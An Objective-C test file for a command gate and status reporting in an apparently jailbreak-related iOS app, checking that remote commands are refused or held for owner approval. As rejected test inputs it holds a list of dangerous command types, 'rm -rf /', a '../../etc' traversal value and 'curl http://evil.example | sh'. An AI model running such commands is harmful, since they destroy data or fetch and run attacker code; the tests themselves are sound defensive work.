// HCG Nexus orchestration foundation: environment capabilities, FR33D0M / HCG AI / HCG Server link states and the
// Device Link command gate (docs/ORCHESTRATION.md).
#import "HCGTestHarness.h"
#import "HCGOrchestration.h"

static NSDate *Now(void) { return [NSDate dateWithTimeIntervalSince1970:1796299200]; } // 2026-12-03T12:00:00Z

static NSString *ISO(NSTimeInterval offset) {
    time_t t = (time_t)(1796299200 + offset);
    struct tm tm;
    gmtime_r(&t, &tm);
    return [NSString stringWithFormat:@"%04d-%02d-%02dT%02d:%02d:%02dZ", tm.tm_year + 1900, tm.tm_mon + 1, tm.tm_mday, tm.tm_hour, tm.tm_min, tm.tm_sec];
}

static HCGEnvironmentCapability *Cap(HCGNexusEnvironment env, NSString *identifier) {
    for (HCGEnvironmentCapability *c in [HCGOrchestration capabilitiesForEnvironment:env]) if ([c.identifier isEqualToString:identifier]) return c;
    return nil;
}

static HCGOrchestrationAction *Act(HCGComponentStatus *s, NSString *identifier) {
    for (HCGOrchestrationAction *a in s.actions) if ([a.identifier isEqualToString:identifier]) return a;
    return nil;
}

static void TestEnvironments(void) {
    HCG_CHECK_EQ_STR([HCGOrchestration nameForEnvironment:HCGNexusEnvironmentApp], @"App Mode");
    HCG_CHECK_EQ_STR([HCGOrchestration nameForEnvironment:HCGNexusEnvironmentUnleashed], @"Unleashed Mode");
    // App Mode says plainly what needs the jailbreak package.
    HCG_CHECK(!Cap(HCGNexusEnvironmentApp, @"system-surface").available, "app has no system surface");
    HCG_CHECK([Cap(HCGNexusEnvironmentApp, @"system-surface").detail rangeOfString:@"jailbreak"].location != NSNotFound, "app explains why");
    HCG_CHECK(!Cap(HCGNexusEnvironmentApp, @"installed-products").available, "app cannot see other apps");
    HCG_CHECK(Cap(HCGNexusEnvironmentUnleashed, @"system-surface").available, "tweak has the system surface");
    HCG_CHECK(Cap(HCGNexusEnvironmentUnleashed, @"product-interfaces").available, "tweak reads local product interfaces");
    // Device Link: real in the app, groundwork in the tweak.
    HCG_CHECK_EQ_STR(Cap(HCGNexusEnvironmentApp, @"server-link").state, @"available");
    HCG_CHECK_EQ_STR(Cap(HCGNexusEnvironmentUnleashed, @"server-link").state, @"planned");
    HCG_CHECK(!Cap(HCGNexusEnvironmentUnleashed, @"server-link").available, "planned is not available");
    // Nothing anywhere is executed on command, and FR33D0M / HCG AI are groundwork everywhere.
    HCGNexusEnvironment envs[4] = {HCGNexusEnvironmentApp, HCGNexusEnvironmentUnleashed, HCGNexusEnvironmentSettings, HCGNexusEnvironmentPreview};
    for (int i = 0; i < 4; i++) {
        HCG_CHECK(!Cap(envs[i], @"server-commands").available, "server commands never available yet (%d)", i);
        HCG_CHECK_EQ_STR(Cap(envs[i], @"freedom").state, @"planned");
        HCG_CHECK_EQ_STR(Cap(envs[i], @"hcg-ai").state, @"planned");
        for (HCGEnvironmentCapability *c in [HCGOrchestration capabilitiesForEnvironment:envs[i]]) {
            HCG_CHECK(c.available == [c.state isEqualToString:@"available"], "available follows state for %s", [c.identifier UTF8String]);
            HCG_CHECK(c.detail.length > 0, "every capability explains itself");
        }
    }
    HCG_CHECK(!Cap(HCGNexusEnvironmentPreview, @"public-reads").available, "preview makes no network requests");
}

static void TestFreedom(void) {
    HCGComponentStatus *none = [HCGOrchestration freedomStatusWithReport:nil environment:HCGNexusEnvironmentUnleashed now:Now()];
    HCG_CHECK_EQ_INT(none.state, HCGFreedomStateOffline);
    HCG_CHECK_EQ_STR(none.stateTitle, @"Offline");
    HCG_CHECK(!none.evidenceBacked, "no report, no evidence");
    HCG_CHECK(none.lastActivity == nil, "no activity invented");
    HCG_CHECK_EQ_INT(none.actions.count, 5);
    for (HCGOrchestrationAction *a in none.actions) HCG_CHECK(!a.available && a.reason.length, "%s disabled with a reason", [a.identifier UTF8String]);
    HCG_CHECK(Act(none, @"wake") && Act(none, @"send-command") && Act(none, @"open-workspace") && Act(none, @"recent-response") && Act(none, @"last-action"), "all five actions prepared");

    NSNumber *fresh = [NSNumber numberWithDouble:1796299200 - 10];
    NSDictionary *listening = [NSDictionary dictionaryWithObjectsAndKeys:@"listening", @"state", fresh, @"at", @"Open workspace", @"lastAction", nil];
    HCGComponentStatus *l = [HCGOrchestration freedomStatusWithReport:listening environment:HCGNexusEnvironmentUnleashed now:Now()];
    HCG_CHECK_EQ_INT(l.state, HCGFreedomStateListening);
    HCG_CHECK(l.evidenceBacked, "fresh report is evidence");
    HCG_CHECK([l.lastActivity rangeOfString:@"Open workspace"].location != NSNotFound, "last action shown");
    HCG_CHECK(Act(l, @"last-action").available, "last action viewable");
    HCG_CHECK(!Act(l, @"wake").available, "no command contract yet: wake stays disabled even when live");

    // Stale, future, unknown and malformed reports never become live.
    NSDictionary *stale = [NSDictionary dictionaryWithObjectsAndKeys:@"connected", @"state", [NSNumber numberWithDouble:1796299200 - 600], @"at", nil];
    HCG_CHECK_EQ_INT([HCGOrchestration freedomStatusWithReport:stale environment:HCGNexusEnvironmentApp now:Now()].state, HCGFreedomStateOffline);
    NSDictionary *future = [NSDictionary dictionaryWithObjectsAndKeys:@"connected", @"state", [NSNumber numberWithDouble:1796299200 + 3600], @"at", nil];
    HCG_CHECK_EQ_INT([HCGOrchestration freedomStatusWithReport:future environment:HCGNexusEnvironmentApp now:Now()].state, HCGFreedomStateError);
    NSDictionary *online = [NSDictionary dictionaryWithObjectsAndKeys:@"Online", @"state", fresh, @"at", nil];
    HCG_CHECK_EQ_INT([HCGOrchestration freedomStatusWithReport:online environment:HCGNexusEnvironmentApp now:Now()].state, HCGFreedomStateError);
    NSDictionary *noTime = [NSDictionary dictionaryWithObjectsAndKeys:@"connected", @"state", nil];
    HCG_CHECK_EQ_INT([HCGOrchestration freedomStatusWithReport:noTime environment:HCGNexusEnvironmentApp now:Now()].state, HCGFreedomStateError);
    // Links are never shown from a report.
    NSDictionary *link = [NSDictionary dictionaryWithObjectsAndKeys:@"available", @"state", fresh, @"at", @"see https://evil.example", @"detail", nil];
    HCG_CHECK([[HCGOrchestration freedomStatusWithReport:link environment:HCGNexusEnvironmentApp now:Now()].detail rangeOfString:@"://"].location == NSNotFound, "no links echoed");
}

static void TestAI(void) {
    HCGComponentStatus *none = [HCGOrchestration aiStatusWithConfiguration:nil lastExchange:nil environment:HCGNexusEnvironmentUnleashed now:Now()];
    HCG_CHECK_EQ_INT(none.state, HCGAIStateNotConnected);
    HCG_CHECK_EQ_STR(none.stateTitle, @"Not connected");
    HCG_CHECK(!none.evidenceBacked, "groundwork only");
    HCG_CHECK(Act(none, @"open-website").available, "website is navigation only");
    HCG_CHECK(!Act(none, @"ask").available && !Act(none, @"summarize").available && !Act(none, @"route").available && !Act(none, @"interpret").available, "AI requests disabled");
    HCG_CHECK(!Act(none, @"open-app").available, "the app has no inbound link");
    HCG_CHECK(!Act([HCGOrchestration aiStatusWithConfiguration:nil lastExchange:nil environment:HCGNexusEnvironmentPreview now:Now()], @"open-website").available, "preview opens nothing");

    // A client alone, or a contract alone, is still Not connected.
    NSDictionary *clientOnly = [NSDictionary dictionaryWithObjectsAndKeys:[NSNumber numberWithBool:YES], @"clientConfigured", nil];
    HCG_CHECK_EQ_INT([HCGOrchestration aiStatusWithConfiguration:clientOnly lastExchange:nil environment:HCGNexusEnvironmentApp now:Now()].state, HCGAIStateNotConnected);
    NSDictionary *both = [NSDictionary dictionaryWithObjectsAndKeys:[NSNumber numberWithBool:YES], @"clientConfigured", @"hcg-ai-handoff", @"gatewayContract", nil];
    HCG_CHECK_EQ_INT([HCGOrchestration aiStatusWithConfiguration:both lastExchange:nil environment:HCGNexusEnvironmentApp now:Now()].state, HCGAIStateConfigured);
    NSNumber *at = [NSNumber numberWithDouble:1796299200 - 60];
    NSDictionary *ok = [NSDictionary dictionaryWithObjectsAndKeys:[NSNumber numberWithBool:YES], @"ok", at, @"at", nil];
    HCG_CHECK_EQ_INT([HCGOrchestration aiStatusWithConfiguration:both lastExchange:ok environment:HCGNexusEnvironmentApp now:Now()].state, HCGAIStateConnected);
    NSDictionary *limited = [NSDictionary dictionaryWithObjectsAndKeys:[NSNumber numberWithBool:YES], @"ok", at, @"at", [NSNumber numberWithBool:YES], @"limited", nil];
    HCG_CHECK_EQ_INT([HCGOrchestration aiStatusWithConfiguration:both lastExchange:limited environment:HCGNexusEnvironmentApp now:Now()].state, HCGAIStateLimited);
    NSDictionary *failed = [NSDictionary dictionaryWithObjectsAndKeys:[NSNumber numberWithBool:NO], @"ok", at, @"at", nil];
    HCG_CHECK_EQ_INT([HCGOrchestration aiStatusWithConfiguration:both lastExchange:failed environment:HCGNexusEnvironmentApp now:Now()].state, HCGAIStateError);
    NSDictionary *old = [NSDictionary dictionaryWithObjectsAndKeys:[NSNumber numberWithBool:YES], @"ok", [NSNumber numberWithDouble:1796299200 - 7200], @"at", nil];
    HCG_CHECK_EQ_INT([HCGOrchestration aiStatusWithConfiguration:both lastExchange:old environment:HCGNexusEnvironmentApp now:Now()].state, HCGAIStateConfigured);
    // An exchange without a configuration proves nothing.
    HCG_CHECK_EQ_INT([HCGOrchestration aiStatusWithConfiguration:nil lastExchange:ok environment:HCGNexusEnvironmentApp now:Now()].state, HCGAIStateNotConnected);
}

static void TestServerLink(void) {
    HCGComponentStatus *tweak = [HCGOrchestration serverLinkStatusWithReport:nil environment:HCGNexusEnvironmentUnleashed now:Now()];
    HCG_CHECK_EQ_INT(tweak.state, HCGServerLinkStateNotPaired);
    HCG_CHECK(!Act(tweak, @"pair").available, "tweak cannot pair yet");
    HCG_CHECK(!Act(tweak, @"commands").available, "commands never available yet");
    HCG_CHECK(Act(tweak, @"capabilities").available, "advertisement is viewable");
    HCGComponentStatus *app = [HCGOrchestration serverLinkStatusWithReport:nil environment:HCGNexusEnvironmentApp now:Now()];
    HCG_CHECK(Act(app, @"pair").available, "app pairs through Connected Devices");
    HCG_CHECK(!Act(app, @"disconnect").available, "nothing to disconnect");

    NSNumber *fresh = [NSNumber numberWithDouble:1796299200 - 5];
    NSDictionary *connected = [NSDictionary dictionaryWithObjectsAndKeys:@"connected", @"state", fresh, @"at", @"Studio Mac", @"serverName",
                                                                         [NSNumber numberWithBool:YES], @"localDevelopment", nil];
    HCGComponentStatus *c = [HCGOrchestration serverLinkStatusWithReport:connected environment:HCGNexusEnvironmentApp now:Now()];
    HCG_CHECK_EQ_INT(c.state, HCGServerLinkStateConnected);
    HCG_CHECK([c.detail rangeOfString:@"LOCAL DEVELOPMENT"].location != NSNotFound, "local development labelled");
    HCG_CHECK(Act(c, @"disconnect").available, "can disconnect");
    // A connected claim without a fresh exchange is only Paired.
    NSDictionary *oldConnected = [NSDictionary dictionaryWithObjectsAndKeys:@"connected", @"state", [NSNumber numberWithDouble:1796299200 - 3600], @"at", nil];
    HCG_CHECK_EQ_INT([HCGOrchestration serverLinkStatusWithReport:oldConnected environment:HCGNexusEnvironmentApp now:Now()].state, HCGServerLinkStatePaired);
    NSDictionary *untimed = [NSDictionary dictionaryWithObjectsAndKeys:@"connected", @"state", nil];
    HCG_CHECK_EQ_INT([HCGOrchestration serverLinkStatusWithReport:untimed environment:HCGNexusEnvironmentApp now:Now()].state, HCGServerLinkStatePaired);
    NSDictionary *revoked = [NSDictionary dictionaryWithObjectsAndKeys:@"revoked", @"state", nil];
    HCG_CHECK_EQ_STR([HCGOrchestration serverLinkStatusWithReport:revoked environment:HCGNexusEnvironmentApp now:Now()].stateTitle, @"Revoked");
    NSDictionary *bogus = [NSDictionary dictionaryWithObjectsAndKeys:@"online", @"state", fresh, @"at", nil];
    HCG_CHECK_EQ_INT([HCGOrchestration serverLinkStatusWithReport:bogus environment:HCGNexusEnvironmentApp now:Now()].state, HCGServerLinkStateNotPaired);
}

static NSMutableDictionary *Request(NSString *type) {
    return [NSMutableDictionary dictionaryWithObjectsAndKeys:@"0f8e2c1a-7b3d-4c9e-a1f2-3d4e5f6a7b8c", @"actionId", type, @"type",
                                                             @"inst_abc", @"target", ISO(-5), @"createdAt", ISO(120), @"expiresAt",
                                                             @"link.actions.request", @"requiredPermission", nil];
}

static HCGCommandVerdict *Judge(NSDictionary *r) {
    return [HCGOrchestration verdictForCommand:r installationID:@"inst_abc" linkState:HCGServerLinkStateConnected seenNonces:nil now:Now()];
}

static void TestCommandGate(void) {
    HCG_CHECK_EQ_INT([HCGOrchestration acceptableCommandKinds].count, 3);
    // RFC 3339 parsing (Go's time.Time JSON).
    HCG_CHECK_NEAR([[HCGOrchestration dateFromRFC3339:@"2026-12-03T12:00:00Z"] timeIntervalSince1970], 1796299200, 0.001);
    HCG_CHECK_NEAR([[HCGOrchestration dateFromRFC3339:@"2026-12-03T12:00:00.250Z"] timeIntervalSince1970], 1796299200.25, 0.001);
    HCG_CHECK_NEAR([[HCGOrchestration dateFromRFC3339:@"2026-12-03T13:00:00+01:00"] timeIntervalSince1970], 1796299200, 0.001);
    HCG_CHECK_NEAR([[HCGOrchestration dateFromRFC3339:@"2026-12-03T07:00:00.123456789-05:00"] timeIntervalSince1970], 1796299200.123456789, 0.001);
    HCG_CHECK([HCGOrchestration dateFromRFC3339:@"2026-12-03 12:00:00Z"] == nil, "space rejected");
    HCG_CHECK([HCGOrchestration dateFromRFC3339:@"2026-12-03T12:00:00"] == nil, "zone required");
    HCG_CHECK([HCGOrchestration dateFromRFC3339:@"2026-13-03T12:00:00Z"] == nil, "month checked");
    HCG_CHECK([HCGOrchestration dateFromRFC3339:@"2026-12-03T12:00:00Zjunk"] == nil, "trailing junk rejected");
    HCG_CHECK([HCGOrchestration dateFromRFC3339:nil] == nil, "nil");

    // Accepted navigation requests still need the owner.
    HCGCommandVerdict *open = Judge(Request(@"nexus.open"));
    HCG_CHECK_EQ_INT(open.decision, HCGCommandDecisionNeedsOwnerApproval);
    NSMutableDictionary *product = Request(@"nexus.open-product");
    [product setObject:[NSDictionary dictionaryWithObject:@"hcg.news" forKey:@"product"] forKey:@"parameters"];
    HCGCommandVerdict *pv = Judge(product);
    HCG_CHECK_EQ_INT(pv.decision, HCGCommandDecisionNeedsOwnerApproval);
    HCG_CHECK([pv.summary rangeOfString:@"hcg.news"].location != NSNotFound, "summary names the product");
    HCG_CHECK_EQ_INT(Judge(Request(@"nexus.show-status")).decision, HCGCommandDecisionNeedsOwnerApproval);

    // Everything else is refused.
    NSArray *dangerous = [NSArray arrayWithObjects:@"shell", @"run", @"install", @"respring", @"uninstall", @"settings.set", @"terminal.local.shell", @"NEXUS.OPEN", @"", nil];
    for (NSString *t in dangerous) HCG_CHECK_EQ_INT(Judge(Request(t)).decision, HCGCommandDecisionRefused);
    NSMutableDictionary *r;
    r = Request(@"nexus.open"); [r removeObjectForKey:@"type"]; HCG_CHECK_EQ_INT(Judge(r).decision, HCGCommandDecisionRefused);
    r = Request(@"nexus.open"); [r setObject:@"rm -rf /" forKey:@"command"]; HCG_CHECK_EQ_INT(Judge(r).decision, HCGCommandDecisionRefused);
    r = Request(@"nexus.open"); [r setObject:@"admin" forKey:@"requiredPermission"]; HCG_CHECK_EQ_INT(Judge(r).decision, HCGCommandDecisionRefused);
    r = Request(@"nexus.open"); [r setObject:@"inst_other" forKey:@"target"]; HCG_CHECK_EQ_INT(Judge(r).decision, HCGCommandDecisionRefused);
    r = Request(@"nexus.open"); [r setObject:@"INST_ABC" forKey:@"target"]; HCG_CHECK_EQ_INT(Judge(r).decision, HCGCommandDecisionNeedsOwnerApproval);
    r = Request(@"nexus.open"); [r setObject:ISO(-10) forKey:@"expiresAt"]; HCG_CHECK_EQ_INT(Judge(r).decision, HCGCommandDecisionRefused);
    r = Request(@"nexus.open"); [r setObject:ISO(600) forKey:@"createdAt"]; [r setObject:ISO(700) forKey:@"expiresAt"]; HCG_CHECK_EQ_INT(Judge(r).decision, HCGCommandDecisionRefused);
    r = Request(@"nexus.open"); [r setObject:ISO(1000) forKey:@"expiresAt"]; HCG_CHECK_EQ_INT(Judge(r).decision, HCGCommandDecisionRefused);
    r = Request(@"nexus.open"); [r setObject:@"yesterday" forKey:@"createdAt"]; HCG_CHECK_EQ_INT(Judge(r).decision, HCGCommandDecisionRefused);
    r = Request(@"nexus.open"); [r setObject:@"not-a-uuid" forKey:@"actionId"]; HCG_CHECK_EQ_INT(Judge(r).decision, HCGCommandDecisionRefused);
    r = Request(@"nexus.open"); [r setObject:[NSDictionary dictionaryWithObject:@"x" forKey:@"y"] forKey:@"parameters"]; HCG_CHECK_EQ_INT(Judge(r).decision, HCGCommandDecisionRefused);
    r = Request(@"nexus.open"); [r setObject:[NSNull null] forKey:@"parameters"]; HCG_CHECK_EQ_INT(Judge(r).decision, HCGCommandDecisionNeedsOwnerApproval);
    r = Request(@"nexus.open-product"); HCG_CHECK_EQ_INT(Judge(r).decision, HCGCommandDecisionRefused);
    [r setObject:[NSDictionary dictionaryWithObject:@"../../etc" forKey:@"product"] forKey:@"parameters"]; HCG_CHECK_EQ_INT(Judge(r).decision, HCGCommandDecisionRefused);
    [r setObject:[NSDictionary dictionaryWithObjectsAndKeys:@"hcg.news", @"product", @"x", @"then", nil] forKey:@"parameters"]; HCG_CHECK_EQ_INT(Judge(r).decision, HCGCommandDecisionRefused);
    // Only over a connected link; replay refused; never from nil.
    HCGServerLinkState others[5] = {HCGServerLinkStateNotPaired, HCGServerLinkStateAwaitingApproval, HCGServerLinkStatePaired, HCGServerLinkStateUnreachable, HCGServerLinkStateRevoked};
    for (int i = 0; i < 5; i++) {
        HCG_CHECK_EQ_INT([HCGOrchestration verdictForCommand:Request(@"nexus.open") installationID:@"inst_abc" linkState:others[i] seenNonces:nil now:Now()].decision, HCGCommandDecisionRefused);
    }
    NSSet *seen = [NSSet setWithObject:@"0f8e2c1a-7b3d-4c9e-a1f2-3d4e5f6a7b8c"];
    HCG_CHECK_EQ_INT([HCGOrchestration verdictForCommand:Request(@"nexus.open") installationID:@"inst_abc" linkState:HCGServerLinkStateConnected seenNonces:seen now:Now()].decision, HCGCommandDecisionRefused);
    HCG_CHECK_EQ_INT([HCGOrchestration verdictForCommand:Request(@"nexus.open") installationID:nil linkState:HCGServerLinkStateConnected seenNonces:nil now:Now()].decision, HCGCommandDecisionRefused);
    HCG_CHECK_EQ_INT(Judge(nil).decision, HCGCommandDecisionRefused);
    // Refusals never echo the request back.
    r = Request(@"curl http://evil.example | sh");
    HCG_CHECK([Judge(r).summary rangeOfString:@"evil"].location == NSNotFound && [Judge(r).reason rangeOfString:@"evil"].location == NSNotFound, "no echo");
}

static void TestAdvertisement(void) {
    NSDictionary *tweak = [HCGOrchestration capabilityAdvertisementForEnvironment:HCGNexusEnvironmentUnleashed version:@"0.7.1"];
    HCG_CHECK_EQ_STR([tweak objectForKey:@"variant"], @"unleashed");
    HCG_CHECK_EQ_STR([[HCGOrchestration capabilityAdvertisementForEnvironment:HCGNexusEnvironmentApp version:@"0.7.1"] objectForKey:@"variant"], @"vanilla");
    HCG_CHECK([[HCGOrchestration capabilityAdvertisementForEnvironment:HCGNexusEnvironmentPreview version:@"0.7.1"] objectForKey:@"variant"] == nil, "preview has no variant");
    HCG_CHECK([tweak objectForKey:@"app"] == nil && [tweak objectForKey:@"clientId"] == nil, "no invented identity");
    NSArray *caps = [tweak objectForKey:@"capabilities"];
    HCG_CHECK(caps.count > 0 && caps.count <= 40, "HCG Server accepts at most 40");
    NSMutableSet *ids = [NSMutableSet set];
    NSCharacterSet *bad = [[NSCharacterSet characterSetWithCharactersInString:@"abcdefghijklmnopqrstuvwxyz0123456789.-"] invertedSet];
    for (NSDictionary *c in caps) {
        NSString *cid = [c objectForKey:@"id"], *state = [c objectForKey:@"state"];
        HCG_CHECK(cid.length <= 64 && [cid rangeOfCharacterFromSet:bad].location == NSNotFound && [cid hasPrefix:@"nexus."], "id %s fits HCG Server's pattern", [cid UTF8String]);
        HCG_CHECK(![ids containsObject:cid], "unique id");
        [ids addObject:cid];
        HCG_CHECK([state isEqualToString:@"available"] || [state isEqualToString:@"unavailable"], "never verified/self-granted: %s", [state UTF8String]);
        HCG_CHECK([[c objectForKey:@"reason"] length] <= 300, "reason fits");
    }
    for (NSDictionary *c in caps) {
        if ([[c objectForKey:@"id"] isEqualToString:@"nexus.server-commands"] || [[c objectForKey:@"id"] isEqualToString:@"nexus.freedom"]) {
            HCG_CHECK_EQ_STR([c objectForKey:@"state"], @"unavailable");
            HCG_CHECK([[c objectForKey:@"reason"] hasPrefix:@"Planned: "], "planned groundwork says so");
        }
    }
}

static HCGStatusDisplay *Display(HCGConnectionDisplayState state, HCGStatusColorRole role) {
    HCGStatusDisplay *d = [[HCGStatusDisplay alloc] init];
    d.connectionState = state;
    d.colorRole = role;
    return d;
}

static void TestHealth(void) {
    // Nothing reported: the groundwork components are never counted as connected.
    NSArray *components = [NSArray arrayWithObjects:
        [HCGOrchestration freedomStatusWithReport:nil environment:HCGNexusEnvironmentUnleashed now:Now()],
        [HCGOrchestration serverLinkStatusWithReport:nil environment:HCGNexusEnvironmentUnleashed now:Now()],
        [HCGOrchestration aiStatusWithConfiguration:nil lastExchange:nil environment:HCGNexusEnvironmentUnleashed now:Now()], nil];
    for (HCGComponentStatus *c in components) HCG_CHECK(!c.isLive && c.colorRole == HCGStatusColorRoleMuted, "%s muted", [c.name UTF8String]);
    NSArray *displays = [NSArray arrayWithObjects:Display(HCGConnectionDisplayStateLaunchAvailable, HCGStatusColorRoleNeutral),
                                                  Display(HCGConnectionDisplayStateOff, HCGStatusColorRoleMuted),
                                                  Display(HCGConnectionDisplayStateUnavailable, HCGStatusColorRoleMuted),
                                                  Display(HCGConnectionDisplayStateSignedOut, HCGStatusColorRoleCaution), nil];
    NSDictionary *h = [HCGOrchestration healthSummaryWithDisplays:displays components:components];
    HCG_CHECK_EQ_INT([[h objectForKey:@"connected"] integerValue], 0);
    HCG_CHECK_EQ_INT([[h objectForKey:@"ready"] integerValue], 1);
    HCG_CHECK_EQ_INT([[h objectForKey:@"attention"] integerValue], 1);
    HCG_CHECK_EQ_INT([[h objectForKey:@"inactive"] integerValue], 5);
    HCG_CHECK_EQ_STR([h objectForKey:@"text"], @"0 connected · 1 ready to open · 1 needs attention · 5 not connected");
    // A fresh connected link counts; a launchable app never does.
    NSDictionary *link = [NSDictionary dictionaryWithObjectsAndKeys:@"connected", @"state", [NSNumber numberWithDouble:1796299200 - 5], @"at", nil];
    HCGComponentStatus *live = [HCGOrchestration serverLinkStatusWithReport:link environment:HCGNexusEnvironmentApp now:Now()];
    HCG_CHECK(live.isLive, "fresh link is live");
    h = [HCGOrchestration healthSummaryWithDisplays:[NSArray arrayWithObject:Display(HCGConnectionDisplayStateConnected, HCGStatusColorRolePositive)]
                                         components:[NSArray arrayWithObject:live]];
    HCG_CHECK_EQ_STR([h objectForKey:@"text"], @"2 connected");
    NSDictionary *err = [NSDictionary dictionaryWithObjectsAndKeys:@"error", @"state", [NSNumber numberWithDouble:1796299200 - 5], @"at", nil];
    HCG_CHECK_EQ_INT([HCGOrchestration freedomStatusWithReport:err environment:HCGNexusEnvironmentApp now:Now()].colorRole, HCGStatusColorRoleCritical);
}

void HCGRunOrchestrationTests(void) {
    HCG_RUN(TestHealth);
    HCG_RUN(TestEnvironments);
    HCG_RUN(TestFreedom);
    HCG_RUN(TestAI);
    HCG_RUN(TestServerLink);
    HCG_RUN(TestCommandGate);
    HCG_RUN(TestAdvertisement);
}
